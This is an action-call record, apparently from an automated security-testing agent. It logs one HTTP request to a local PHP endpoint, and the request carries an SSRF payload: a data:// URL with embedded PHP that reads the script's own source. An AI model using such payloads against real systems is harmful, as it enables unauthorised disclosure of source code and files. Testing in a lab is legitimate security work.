# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try to read PHP source via SSRF using data:// or other protocols","directly_call_identifier":"ssrf_read_php_source_sku_url","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=data%3A%2F%2Ftext%2Fplain%3Bbase64%2C%3C%3Fphp%20echo%20file_get_contents%28%27sku_url.php%27%29%3B%20%3F%3E","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"source_code_analysis","op":"doing"}]}
```

